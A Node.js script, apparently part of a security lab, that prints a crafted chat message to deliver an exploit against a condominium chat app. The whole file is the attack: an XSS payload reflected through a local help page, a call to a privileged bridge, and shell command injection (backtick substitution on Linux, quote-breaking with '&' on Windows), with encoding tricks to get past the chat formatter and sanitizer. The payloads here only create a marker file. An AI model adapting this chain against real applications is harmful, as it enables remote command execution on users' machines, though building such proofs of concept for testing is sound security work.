// Prints the exact chat message an attacker would send to deliver the V8
// foreign-script exploit, with an absolute file:// path to the QuickNotes
// help page (the foreign gadget).
//
//   node third-party-app/generate-chat-link.js
//
// Paste the printed line into the condominium-app chat as the "attacker"
// (any resident account works), then click "Open in app" as the victim.

const path = require('path');

const gadget = path.resolve(__dirname, 'help-center.html');

// encodeURIComponent leaves ( ) ' * ! ~ unescaped. The chat formatter parses
// the link as markdown [label](target) and its regex stops at the FIRST literal
// ")", which would truncate the URL right inside previewAttachment(...). It also
// treats "*" as italic. So we percent-encode those extra characters too, to keep
// the whole payload intact through the formatter and the sanitizer.
function enc(s) {
  return encodeURIComponent(s).replace(/[()'*!~]/g, (c) =>
    '%' + c.charCodeAt(0).toString(16).toUpperCase());
}

// The markup that the foreign page will reflect into its DOM via innerHTML.
// <img src=x> fails to load, so onerror fires and runs our JavaScript. That
// JavaScript calls the privileged bridge (window.condoAPI) that the preview
// window handed to this foreign page, reaching the V3-B exec() sink.
//
// chat:previewAttachment picks the command by platform:
//   linux : head -c 300 "<DOCUMENTS_DIR>/<ref>"
//   win32 : more        "<DOCUMENTS_DIR>\<ref>"
//
// On Linux the ref uses BACKTICKS (command substitution runs INSIDE the double
// quotes, so we never break out of the quoting).
//
// On Windows (cmd.exe) there is no backtick substitution, so the ref must CLOSE
// the double quote and chain a new command with "&". Those double quotes would
// normally terminate the onerror="..." HTML attribute early (killing the
// payload before onerror ever fires), so we write them as the HTML entity
// &quot;. The entity does NOT end the attribute; the DOM parser decodes it back
// to a real " only when it builds the ref string passed to previewAttachment().
const innerPayload = process.platform === 'win32'
  // ref -> x" & echo pwned> "%TEMP%\xguard_v8_pwned.txt" & "
  // The path separator is written as \\ so that, after the DOM decodes the
  // attribute, the onerror JS string literal '...%TEMP%\\xguard...' parses to a
  // single backslash. A single \ would make JS read \x as an (invalid) hex
  // escape and the onerror handler would throw before calling the bridge.
  ? 'x&quot; & echo pwned> &quot;%TEMP%\\\\xguard_v8_pwned.txt&quot; & &quot;'
  // ref -> `touch /tmp/xguard_v8_pwned`
  : '`touch /tmp/xguard_v8_pwned`';

const payload =
  `<img src=x onerror="condoAPI.previewAttachment('` +
  innerPayload +
  `')">`;

// On Windows gadget is C:\...\help-center.html; a file URL needs three slashes
// and forward slashes (file:///C:/.../help-center.html).
const fileUrl = `file:///${gadget.replace(/\\/g, '/')}`;
const url = `${fileUrl}?q=${enc(payload)}`;

console.log(`[Open help](${url})`);
